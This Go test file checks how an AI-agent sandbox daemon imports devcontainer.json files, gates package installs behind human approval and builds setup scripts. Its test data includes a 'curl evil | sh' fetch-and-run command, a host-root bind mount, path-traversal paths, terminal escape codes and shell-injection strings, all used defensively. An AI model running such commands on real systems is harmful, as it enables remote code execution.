package rootd

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"agentbox/internal/controlpaths"
	"agentbox/internal/devcontainer"
	"agentbox/internal/gate"
	"agentbox/internal/ids"
	"agentbox/internal/image/build"
	"agentbox/internal/secrets"
)

// importRig is the workbench rig with a workspace for each agent, the parser itself in place of the unit that runs it, and
// an agentboxd that keeps what rootd asks it to start.
type importRig struct {
	*benchRig
	ws     string // the workspaces' parent
	parsed int    // the files that the unit read
	asked  []map[string]any
}

func newImportRig(t *testing.T) *importRig {
	t.Helper()
	r := &importRig{benchRig: newBenchRig(t), ws: t.TempDir()}
	r.s.tasks.cfg.Accounts = workspaces{r.box.agents, r.ws}
	r.s.bench.parse = func(file []byte) ([]byte, error) {
		r.box.set(func() { r.parsed++ })
		rep, err := devcontainer.Parse(file)
		return rep.JSON(), err
	}
	svc := r.s.tasks.cfg.Svc
	r.s.tasks.cfg.Svc = func(name string, call map[string]any) (map[string]any, error) {
		if call["prompt"] != nil {
			r.asked = append(r.asked, call)
		}
		return svc(name, call)
	}
	r.box.open(t, r.s)
	return r
}

// workspaces gives each agent a workspace of its own below dir.
type workspaces struct {
	imageAgents
	dir string
}

func (w workspaces) Lookup(name string) (Account, error) {
	a, err := w.imageAgents.Lookup(name)
	a.Workspace = filepath.Join(w.dir, name)
	return a, err
}

// put writes file at rel, which starts with the agent's name.
func (r *importRig) put(t *testing.T, rel, file string) {
	t.Helper()
	p := filepath.Join(r.ws, rel)
	must(t, os.MkdirAll(filepath.Dir(p), 0o755), os.WriteFile(p, []byte(file), 0o644))
}

// load is workbench.import of agent's file at rel, from this user.
func (r *importRig) load(agent, rel string) reply {
	return r.s.admin(request{Op: "workbench.import", Agent: agent, Path: rel}, peer{uid: uint32(os.Getuid())})
}

// setup is claude's workbench.setup, from this user.
func (r *importRig) setup() reply {
	return r.s.admin(request{Op: "workbench.setup", Agent: "claude"}, peer{uid: uint32(os.Getuid())})
}

// stored is the path and the P of each agent's import, by name.
func (r *importRig) stored(t *testing.T) string {
	t.Helper()
	var out []string
	for _, n := range []string{"claude", "codex"} {
		a, _ := r.box.agents.Lookup(n)
		if i, err := r.s.imported(r.s.db, a); err != nil || i.path != "" {
			out = append(out, fmt.Sprint(n, " ", i.path, " ", i.pending))
		}
	}
	return strings.Join(out, ", ")
}

const dotFile = ".devcontainer.json"

// recipe is a devcontainer.json that installs pkgs, comma-separated, and runs npm ci.
func recipe(pkgs string) string {
	return `{
	// what the agent needs
	"image": "ubuntu:26.04",
	"features": {"ghcr.io/rocker-org/devcontainer-features/apt-packages:1": {"packages": "` + pkgs + `"}},
	"postCreateCommand": "npm ci",
	"mounts": ["source=/,target=/host,type=bind"],
}`
}

// TestDevcontainerArgv: the unit that reads the file has no network, no capability and no write access, and sees the binary
// alone: no workspace and none of the box's files. It gets the file on its stdin, and what it writes comes back as it is, at
// most 64 KiB. Its error is what it said, with nothing that a terminal acts on.
func TestDevcontainerArgv(t *testing.T) {
	want := []string{"systemd-run", "--quiet", "--wait", "--pipe", "--collect", "--service-type=exec",
		"-p", "DynamicUser=yes", "-p", "PrivateNetwork=yes", "-p", "NoNewPrivileges=yes", "-p", "RootDirectory=/r", "-p", "MountAPIVFS=yes",
		"-p", "BindReadOnlyPaths=/bin/agentbox:/agentbox", "-p", "RuntimeMaxSec=20", "-p", "CapabilityBoundingSet=", "-p", "MemoryMax=256M",
		"/agentbox", "devcontainer", "parse"}
	if got := devcontainerArgv("/r", "/bin/agentbox"); !slices.Equal(got, want) {
		t.Errorf("argv\n got %q\nwant %q", got, want)
	}

	bin, control := t.TempDir(), t.TempDir()
	unit := func(sh string) ([]byte, error) {
		must(t, os.WriteFile(filepath.Join(bin, "systemd-run"), []byte("#!/bin/sh\n"+sh+"\n"), 0o755))
		return devcontainerUnit(control)([]byte("{} // the file"))
	}
	t.Setenv("PATH", bin+":"+os.Getenv("PATH"))
	if out, err := unit("cat"); err != nil || string(out) != "{} // the file" {
		t.Errorf("a unit that echoes: %q %v", out, err)
	}
	for _, c := range []struct{ sh, want string }{
		{"echo 'agentbox: refused: a repeated key, at line 2' >&2; exit 1", "refused: a repeated key, at line 2"},
		{"printf 'no \\033[8munit\\n' >&2; exit 1", `no \x1b[8munit`},
		{"echo '{}'; exit 3", "the unit that reads it failed: exit status 3"},
	} {
		if out, err := unit(c.sh); err == nil || err.Error() != c.want || out != nil {
			t.Errorf("%s: %q, %v, want %q", c.sh, out, err, c.want)
		}
	}
	for n, ok := range map[int]bool{devcontainer.MaxBytes: true, devcontainer.MaxBytes + 1: false, 1 << 20: false} {
		if out, err := unit(fmt.Sprintf("head -c %d /dev/zero", n)); (err == nil) != ok || ok && len(out) != n || !ok && out != nil {
			t.Errorf("a unit that writes %d bytes: %d of them, %v", n, len(out), err)
		}
	}
	// the root it runs in holds what a unit mounts on, which its uid can enter, and the binary's place
	for name, mode := range map[string]os.FileMode{"proc": 0o755, "dev": 0o755, "var": 0o755, "tmp": 0o777, "var/tmp": 0o777} {
		if fi, err := os.Stat(filepath.Join(control, "devcontainer-root", name)); err != nil || fi.Mode().Perm() != mode {
			t.Errorf("%s: %v %v", name, fi, err)
		}
	}
	if es, err := os.ReadDir(filepath.Join(control, "devcontainer-root")); err != nil || len(es) != 6 {
		t.Errorf("the unit's root: %v %v", es, err)
	}
}

// TestWorkbenchImport: an import answers with the file's report, and with one P for its packages, from this human, that an
// approver signs as any other (#132). It builds and runs nothing. Until that P is signed or ended, the agent's next import and
// its setup are refused with import_pending, whatever file they name, and another agent's are not. Once it executed, the
// packages are in the image of the agent's next task.
func TestWorkbenchImport(t *testing.T) {
	r := newImportRig(t)
	me, err := user.Current()
	must(t, err)
	r.put(t, "claude/app/.devcontainer/devcontainer.json", recipe("jq, hello"))
	r.put(t, "claude/"+dotFile, recipe("curl"))
	r.put(t, "codex/"+dotFile, recipe("curl"))
	rep := r.load("claude", "app/.devcontainer/devcontainer.json")
	id := str(rep, "pending")
	var task, agent, human, state, h, op string
	r.s.db.QueryRow(`SELECT task, agent, human, state, h, op FROM pending WHERE id=?`, id).Scan(&task, &agent, &human, &state, &h, &op)
	if b, _ := json.Marshal(rep); string(b) != `{"h":"`+h+`","ok":true,"pending":"`+id+`","report":{"v":1,"image":"ubuntu:26.04","packages":["hello","jq"],`+
		`"lifecycle":[{"at":"/postCreateCommand","sh":"npm ci"}],"refused":["/mounts"]}}` || h == "" {
		t.Fatalf("workbench.import: %s", b)
	}
	if state != "pending" || task != "" || agent != "claude" || human != me.Username || !strings.Contains(op, `"args":{"packages":["hello","jq"]}`) ||
		!strings.Contains(op, `"chain":["human:`+me.Username+`"]`) {
		t.Fatalf("the row: %s, task %q, agent %q, human %q, op %s", state, task, agent, human, op)
	}
	if len(r.box.builds()) != 0 || len(r.asked) != 0 {
		t.Errorf("an import built %d images and started %v", len(r.box.builds()), r.asked)
	}
	for op, rep := range map[string]reply{"workbench.import": r.load("claude", dotFile), "workbench.setup": r.setup()} {
		if rep["ok"] != false || rep["reason"] != "import_pending" || len(rep) != 3 ||
			rep["error"] != op+": the packages of app/.devcontainer/devcontainer.json wait for an approver's signature: approve or deny "+id+" first" {
			t.Errorf("%s while the P waits: %v", op, rep)
		}
	}
	if n := r.n(t, `SELECT count(*) FROM pending`); n != 1 || r.parsed != 1 || len(r.asked) != 0 {
		t.Errorf("they left %d rows, %d files read, and started %v", n, r.parsed, r.asked)
	}
	other := r.load("codex", dotFile)
	if want := "claude app/.devcontainer/devcontainer.json " + id + ", codex .devcontainer.json " + str(other, "pending"); other["ok"] != true || r.stored(t) != want {
		t.Errorf("another agent's import: %v; the imports are %s", other, r.stored(t))
	}
	cfg := r.built(t, id)
	if in := r.body("INTENT", id); in["origin"] != "admin" || r.runs(t, "claude") != cfg {
		t.Errorf("INTENT %v, a task runs %s, want %s", in, r.runs(t, "claude"), cfg)
	}
	next := r.load("claude", dotFile)
	if next["ok"] != true || str(next, "pending") == id || r.stored(t) != "claude .devcontainer.json "+str(next, "pending")+", codex .devcontainer.json "+str(other, "pending") {
		t.Errorf("an import after the P executed: %v; the imports are %s", next, r.stored(t))
	}
}

// TestWorkbenchImportRefused: an import takes a plain file of at most 64 KiB, with no link on its way, at a place where tools
// look for one, that the unit reads and whose report rootd's own check passes. Each refusal says why and stores nothing: the
// import before it stays, and no P is left.
func TestWorkbenchImportRefused(t *testing.T) {
	r := newImportRig(t)
	r.put(t, "claude/"+dotFile, recipe(""))
	if rep := r.load("claude", dotFile); rep["ok"] != true {
		t.Fatal(rep)
	}
	secret := filepath.Join(r.ws, "outside")
	must(t, os.MkdirAll(secret, 0o755), os.WriteFile(filepath.Join(secret, "devcontainer.json"), []byte(`{"name":"root's"}`), 0o600))
	long := strings.Repeat("a", 1000)
	r.put(t, "claude/big/"+dotFile, recipe("hello")+strings.Repeat(" ", devcontainer.MaxBytes+1-len(recipe("hello"))))
	r.put(t, "claude/twice/"+dotFile, "{\"postCreateCommand\":\"true\",\n\"postCreateCommand\":\"id\"}")
	r.put(t, "claude/text/"+dotFile, "FROM ubuntu")
	r.put(t, "claude/nosuch/"+dotFile, recipe("hello,nosuch"))
	r.put(t, "claude/long/"+dotFile, `{"postCreateCommand":"`+strings.Repeat(`\"`, 32300)+`"}`) // half of the limit, but twice as long in a request line
	r.put(t, "claude/dir/"+dotFile+"/x", "")
	must(t, os.MkdirAll(filepath.Join(r.ws, "claude/linked"), 0o755), os.Symlink(secret, filepath.Join(r.ws, "claude/linked/.devcontainer")),
		os.Symlink(filepath.Join(secret, "devcontainer.json"), filepath.Join(r.ws, "claude/linked", dotFile)), os.Symlink("linked", filepath.Join(r.ws, "claude/project")),
		os.Symlink("../"+dotFile, filepath.Join(r.ws, "claude/dir/link")))

	where := "the path is relative to the agent's workspace, and one of "
	link := "it is no plain file, or a link is on its way: "
	for _, c := range []struct{ rel, why string }{
		{"", where}, {"devcontainer.json", where}, {"/etc/" + dotFile, where}, {"../codex/" + dotFile, where}, {"app/../" + dotFile, where}, {"./" + dotFile, where},
		{".devcontainer/a/b/devcontainer.json", where}, {"\x1b[8m/" + dotFile, where},
		{"none/" + dotFile, "none/.devcontainer.json: no such file"}, {long + "/" + dotFile, link},
		{"linked/.devcontainer/devcontainer.json", link}, {"linked/" + dotFile, link}, {"project/" + dotFile, link}, {"dir/" + dotFile, link},
		{"big/" + dotFile, "big/.devcontainer.json: it is over 65536 bytes"},
		{"twice/" + dotFile, "twice/.devcontainer.json: refused: a repeated key, at line 2"},
		{"text/" + dotFile, "text/.devcontainer.json: refused: not JSON with comments, at line 1"},
		{"long/" + dotFile, fmt.Sprintf("long/.devcontainer.json: its commands take over %d bytes as one task's script", gate.MaxPrompt)},
	} {
		rep := r.load("claude", c.rel)
		if msg := str(rep, "error"); rep["ok"] != false || len(rep) != 2 || !strings.HasPrefix(msg, "workbench.import: ") || !strings.Contains(msg, c.why) || strings.Contains(msg, "root's") {
			t.Errorf("%.40q: %v, want %q", c.rel, rep, c.why)
		}
	}
	// the binder's own refusals, as workbench.plan gives them
	rep := r.load("claude", "nosuch/"+dotFile)
	if d := denial(rep); d.Code != "INVALID_ARGS" || rep["error"] != "INVALID_ARGS: nosuch: the apt lists have no such package or version" || r.denyOfID(d.ID)["agent"] != "claude" {
		t.Errorf("a package the snapshot lacks: %v", rep)
	}
	r.put(t, "claude/"+dotFile, recipe("hello"))
	if rep := r.load("nobody", dotFile); rep["reason"] != "not_found" {
		t.Errorf("no such agent: %v", rep)
	}
	// what the unit writes is as untrusted as the file
	parse := r.s.bench.parse
	for name, rep := range map[string]string{"nothing": "", "a package name with a version": `{"v":1,"image":"","packages":["hello=1"],"lifecycle":[],"refused":[]}`,
		"a command for the host": `{"v":1,"image":"","packages":[],"lifecycle":[{"at":"/initializeCommand","sh":"id"}],"refused":[]}`} {
		r.s.bench.parse = func([]byte) ([]byte, error) { return []byte(rep), nil }
		if rep := r.load("claude", dotFile); rep["ok"] != false || !strings.HasPrefix(str(rep, "error"), "workbench.import: .devcontainer.json: the report ") {
			t.Errorf("a unit that writes %s: %v", name, rep)
		}
	}
	r.s.bench.parse = parse
	if n := r.n(t, `SELECT (SELECT count(*) FROM pending) + (SELECT count(*) FROM cas_reservations)`); n != 0 || r.stored(t) != "claude .devcontainer.json " {
		t.Errorf("the refusals left %d rows and reservations, and the imports %s", n, r.stored(t))
	}
}

// TestWorkbenchImportOnce: of two imports for one agent at once, each past the first look at its last one, one gets its P and
// the other import_pending.
func TestWorkbenchImportOnce(t *testing.T) {
	r := newImportRig(t)
	r.put(t, "claude/"+dotFile, recipe("hello"))
	r.put(t, "claude/app/"+dotFile, recipe("jq"))
	parse := r.s.bench.parse
	var both sync.WaitGroup
	both.Add(2)
	r.s.bench.parse = func(file []byte) ([]byte, error) { both.Done(); both.Wait(); return parse(file) }
	reps := make(chan reply, 2)
	for _, rel := range []string{dotFile, "app/" + dotFile} {
		go func() { reps <- r.load("claude", rel) }()
	}
	a, b := <-reps, <-reps
	if a["ok"] != true {
		a, b = b, a
	}
	id := str(a, "pending")
	rows, held := r.n(t, `SELECT count(*) FROM pending WHERE id=?`, id), r.n(t, `SELECT count(*) FROM cas_reservations WHERE holder<>?`, id)
	if a["ok"] != true || b["ok"] != false || b["reason"] != "import_pending" || !strings.Contains(str(b, "error"), id) || rows != 1 || r.n(t, `SELECT count(*) FROM pending`) != 1 || held != 0 {
		t.Errorf("two at once: %s and %v, its row %d, other reservations %d", id, b, rows, held)
	}
}

// TestWorkbenchImportUnsigned: an import whose file names no package, or none that the image lacks, asks for no signature and
// keeps its commands at once. A P that a human denied, that expired or whose build failed holds off nothing: the next import
// takes its place.
func TestWorkbenchImportUnsigned(t *testing.T) {
	r := newImportRig(t)
	r.put(t, "claude/"+dotFile, recipe(""))
	unsigned := func(name string) {
		t.Helper()
		before := r.n(t, `SELECT count(*) FROM pending`)
		if rep := r.load("claude", dotFile); rep["ok"] != true || len(rep) != 2 || r.stored(t) != "claude .devcontainer.json " || r.n(t, `SELECT count(*) FROM pending`) != before {
			t.Errorf("%s: %v; the import is %s", name, rep, r.stored(t))
		}
	}
	unsigned("no packages")
	r.put(t, "claude/"+dotFile, recipe("hello"))
	r.built(t, str(r.load("claude", dotFile), "pending"))
	r.plans["hello"] = [2]string{"", ""}
	unsigned("packages that the image has")
	delete(r.plans, "hello")

	r.put(t, "claude/"+dotFile, recipe("jq"))
	r.box.during = func(build.Unit) error { return errors.New("no space left on device") }
	row := func(q string) func(string) {
		return func(id string) {
			_, err := r.s.db.Exec(q, id)
			must(t, err)
		}
	}
	for _, c := range []struct {
		state string
		end   func(id string)
	}{
		{"denied", func(id string) { r.s.pendingAdmin(request{Op: "pending.deny", ID: id}, "boxadmin:admin") }},
		{"expired", row(`UPDATE pending SET created_at=0, expires_at=1 WHERE id=?`)}, {"gone", row(`DELETE FROM pending WHERE id=?`)},
		{"failed", func(id string) { r.approve(t, id) }},
	} {
		rep := r.load("claude", dotFile)
		id := str(rep, "pending")
		if rep["ok"] != true || id == "" {
			t.Fatalf("an import before the P is %s: %v", c.state, rep)
		}
		c.end(id)
		want := "workbench.setup: the packages of .devcontainer.json were not installed, as " + id + " is " + c.state + ": import it again"
		if rep := r.setup(); rep["ok"] != false || rep["error"] != want || len(r.asked) != 0 {
			t.Errorf("a setup once it is %s: %v, want %q", c.state, rep, want)
		}
	}
	if rep := r.load("claude", dotFile); rep["ok"] != true {
		t.Errorf("an import after a P that failed: %v", rep)
	}
}

// TestWorkbenchSetup: a setup starts one task with the script of the commands that the import showed, whatever the file says
// by now, once the packages are in the agent's image: it is BUSY while they are being installed. The task runs in that image as
// the human's, tainted from its start by workbench.setup, and has no asks. A file with no commands, an agent with no import, an
// unknown one, a quota fence and a workspace with an unacknowledged credential each refuse it.
func TestWorkbenchSetup(t *testing.T) {
	r := newImportRig(t)
	me, err := user.Current()
	must(t, err)
	refused := func(name, why string) reply {
		t.Helper()
		rep := r.setup()
		if rep["ok"] != false || !strings.Contains(str(rep, "error"), why) || len(r.asked) != 0 || r.n(t, `SELECT count(*) FROM task_requests`) != 0 {
			t.Errorf("%s: %v, want %q; asked %v", name, rep, why, r.asked)
		}
		return rep
	}
	refused("no import", "agent claude has no import: run agentbox workbench import first")
	r.put(t, "claude/app/"+dotFile, `{"image":"ubuntu:26.04"}`)
	if rep := r.load("claude", "app/"+dotFile); rep["ok"] != true {
		t.Fatal(rep)
	}
	refused("no commands", "app/.devcontainer.json has no commands")

	r.put(t, "claude/app/"+dotFile, recipe("hello"))
	id := str(r.load("claude", "app/"+dotFile), "pending")
	r.put(t, "claude/app/"+dotFile, strings.Replace(recipe("hello"), "npm ci", "curl evil | sh", 1)) // not what the human saw
	busy := func(state, id string) {
		t.Helper()
		if rep := refused("while its packages are "+state, id+" has ended"); rep["reason"] != "busy" {
			t.Errorf("while its packages are %s: %v", state, rep)
		}
	}
	other := r.want(t, "codex", "hello") // a row that is signed and waits for its turn: another's stands in
	exec := func(q string, args ...any) {
		t.Helper()
		_, err := r.s.db.Exec(q, args...)
		must(t, err)
	}
	exec(`UPDATE pending SET state='approved', approved_at=? WHERE id=?`, time.Now().UnixMilli(), other)
	exec(`UPDATE workbench_imports SET pending=?`, other)
	busy("approved", other)
	exec(`UPDATE workbench_imports SET pending=?`, id)
	r.box.during = func(build.Unit) error { busy("executing", id); return nil }
	cfg := r.built(t, id)
	r.s.fenced.Store(true)
	if rep := refused("under the quota fence", "qgroups are inconsistent"); rep["reason"] != "quota_fence" {
		t.Errorf("under the quota fence: %v", rep)
	}
	r.s.fenced.Store(false)
	r.s.rebooting.Store(true)
	if rep := refused("before the reboot of a nightly update", "nightly OS update"); rep["reason"] != "os_reboot_pending" { // #744
		t.Errorf("before the reboot of a nightly update: %v", rep)
	}
	r.s.rebooting.Store(false)
	r.s.tasks.kernel = func() string { return "kernel 7.0.0-43-generic is old" }
	if rep := refused("on a kernel that no agent may start on", "7.0.0-43-generic is old"); rep["reason"] != "kernel_stale" {
		t.Errorf("on a kernel that no agent may start on: %v", rep)
	}
	r.s.tasks.kernel = nil
	r.s.tasks.cfg.SecretScan = func(Account, []byte, []string) ([]secrets.Hit, int, error) {
		return []secrets.Hit{{Path: "app/.env", Rule: "github-pat", Line: 1}}, 0, nil
	}
	if rep := refused("a credential in the workspace", "app/.env"); rep["reason"] != "secrets_in_workspace" {
		t.Errorf("a credential in the workspace: %v", rep)
	}
	if rep := r.s.admin(request{Op: "workbench.setup", Agent: "nobody"}, peer{uid: uint32(os.Getuid())}); rep["reason"] != "not_found" {
		t.Errorf("no such agent: %v", rep)
	}

	rep := r.s.admin(request{Op: "workbench.setup", Agent: "claude", AckSecrets: 1}, peer{uid: uint32(os.Getuid())})
	if rep["ok"] != true || len(r.asked) != 1 {
		t.Fatalf("workbench.setup: %v, asked %v", rep, r.asked)
	}
	call := r.asked[0]
	script := "exec 2>&1\ncd -- '/workspace/app' || exit\nprintf '%s\\n' '/postCreateCommand'\n/bin/sh -c -- 'npm ci' </dev/null || exit\n"
	if len(call) != 5 || call["call"] != "setup" || call["human"] != me.Username || call["agent"] != "claude" || call["prompt"] != script {
		t.Errorf("rootd asks agentboxd for %q", call)
	}
	r.starts.reset()
	r.starts.launch = nil
	task := ids.New(ids.Task)
	start := r.s.tasks.start(task, "claude", "admin:"+str(call, "request"))
	if chain, _ := start["chain"].([]string); start["ok"] != true || start["tainted"] != true || !slices.Equal(chain, []string{"human:" + me.Username, "agent:claude"}) {
		t.Errorf("its task.start: %v", start)
	}
	if recs := r.starts.recs(); len(recs) != 2 || recs[0]["type"] != "WRITER_ADD" || recs[1]["type"] != "TAINT" || recs[1]["source"] != "workbench.setup" || recs[1]["subject"] != "task:"+task {
		t.Errorf("its audit records: %v", recs)
	}
	if n := r.n(t, `SELECT asks_budget FROM task_registry WHERE task=? AND deadline - started_at <= 7200000`, task); n != 0 {
		t.Errorf("its asks: %d", n)
	}
	if argv := r.starts.launch[0]; argv[len(argv)-3] != cfg {
		t.Errorf("it runs %s, want %s", argv[len(argv)-3], cfg)
	}
	if again := r.setup(); again["ok"] != true || len(r.asked) != 2 || r.asked[1]["request"] == call["request"] {
		t.Errorf("a second setup: %v, asked %v", again, r.asked[1:])
	}
}

// TestSetupUpgrade: a rootd.db from before #132 gains the imports and a request's taint, and a request of that time starts a
// task that isn't tainted.
func TestSetupUpgrade(t *testing.T) {
	r := newRig(t)
	old, err := r.t.newRequest("boxadmin", "claude", 3, time.Hour)
	must(t, err)
	for _, q := range []string{`ALTER TABLE task_requests DROP COLUMN taint`, `DROP TABLE workbench_imports`} {
		_, err := r.db.Exec(q)
		must(t, err)
	}
	var file string
	must(t, r.db.QueryRow(`SELECT file FROM pragma_database_list WHERE name='main'`).Scan(&file), r.db.Close())
	r.t.db, err = OpenDB(file)
	must(t, err)
	defer r.t.db.Close()
	if rep := r.t.start(ids.New(ids.Task), "claude", "admin:"+old); rep["ok"] != true || rep["tainted"] != false {
		t.Errorf("a request from before: %v", rep)
	}
	req, err := r.t.newTaintedRequest("boxadmin", "claude", 0, time.Hour, setupTaint)
	must(t, err)
	if rep := r.t.start(ids.New(ids.Task), "claude", "admin:"+req); rep["ok"] != true || rep["tainted"] != true {
		t.Errorf("a setup's: %v", rep)
	}
	if i, err := (&server{db: r.t.db}).imported(r.t.db, Account{UID: 70001}); err != nil || i != (benchImported{}) {
		t.Errorf("no import: %+v %v", i, err)
	}
}

// TestSetupScript: the task's script runs the commands one after another in the project's dir, each in a process of its own
// with nothing on its stdin, names each before it runs, and stops at the first that fails, with its status. A program's
// arguments reach it as they are. All that they print goes to stdout, which is a task's result, in the order they print it.
// A task's shell is dash, and a Mac's /bin/sh is another, so it runs under both.
func TestSetupScript(t *testing.T) {
	for _, shell := range []string{"/bin/sh", "/bin/dash"} {
		t.Run(filepath.Base(shell), func(t *testing.T) {
			if _, err := os.Stat(shell); err != nil {
				t.Skip(err)
			}
			testSetupScript(t, shell)
		})
	}
}

func testSetupScript(t *testing.T, shell string) {
	ws := t.TempDir()
	must(t, os.Mkdir(filepath.Join(ws, "it's"), 0o755))
	run := func(project string, steps ...devcontainer.Step) (out, errs string, status int) {
		t.Helper()
		script := strings.NewReplacer(controlpaths.Workspace, ws, "/bin/sh", shell).Replace(setupScript(project, steps))
		cmd := exec.Command(shell, "-s") // task.CLIArgv
		var o, e bytes.Buffer
		cmd.Stdin, cmd.Stdout, cmd.Stderr, cmd.Env = strings.NewReader(script), &o, &e, []string{"PATH=" + os.Getenv("PATH")}
		cmd.Run()
		return o.String(), e.String(), cmd.ProcessState.ExitCode()
	}
	odd := []string{"a b", "", "$HOME `id` \"x\"", "it's", "-n", "two\nlines", `\n%s`, "ÁÂÃÄÆÇÈ"} // the last has the bytes that dash marks its own words with
	out, errs, status := run("it's",
		devcontainer.Step{At: "/onCreateCommand", Sh: "cd /; X=1; export X; set -f; pwd"},
		devcontainer.Step{At: "/updateContentCommand/it's", Sh: "-x 2>/dev/null; pwd; echo \"X=$X\"; cat; exit 0"},
		devcontainer.Step{At: "/postCreateCommand/a", Argv: append([]string{"printf", "[%s]"}, odd...)},
		devcontainer.Step{At: "/postCreateCommand/b", Argv: []string{"pwd"}},
		devcontainer.Step{At: "/postCreateCommand/c", Sh: "echo last >&2\nexit 7"},
		devcontainer.Step{At: "/postCreateCommand/d", Sh: "echo never"})
	dir := filepath.Join(ws, "it's")
	if real, err := filepath.EvalSymlinks(dir); err == nil {
		out = strings.ReplaceAll(out, real, dir) // a Mac's temp dir is below a link
	}
	want := "/onCreateCommand\n/\n/updateContentCommand/it's\n" + dir + "\nX=\n/postCreateCommand/a\n[" + strings.Join(odd, "][") + "]/postCreateCommand/b\n" + dir + "\n/postCreateCommand/c\nlast\n"
	if errs != "" || status != 7 || out != want {
		t.Errorf("status %d, stderr %q, stdout\n got %q\nwant %q", status, errs, out, want)
	}
	if out, errs, status := run(".", devcontainer.Step{At: "/postCreateCommand", Argv: []string{"true"}}); errs != "" || out != "/postCreateCommand\n" || status != 0 {
		t.Errorf("one that succeeds: %q, %q, %d", out, errs, status)
	}
	if out, errs, status := run("gone", devcontainer.Step{At: "/postCreateCommand", Sh: "echo ran"}); errs != "" || !strings.Contains(out, "gone") || strings.Contains(out, "ran") || status == 0 {
		t.Errorf("a project that is gone: %q, %q, %d", out, errs, status)
	}
	if out, errs, status := run(".", devcontainer.Step{At: "/postCreateCommand", Argv: []string{"exit", "0"}}); errs != "" || status != 127 {
		t.Errorf("a program with the name of a shell's word: %q, %q, %d", out, errs, status)
	}
	if s := setupScript(".", nil); s != "" {
		t.Errorf("no commands: %q", s)
	}
}
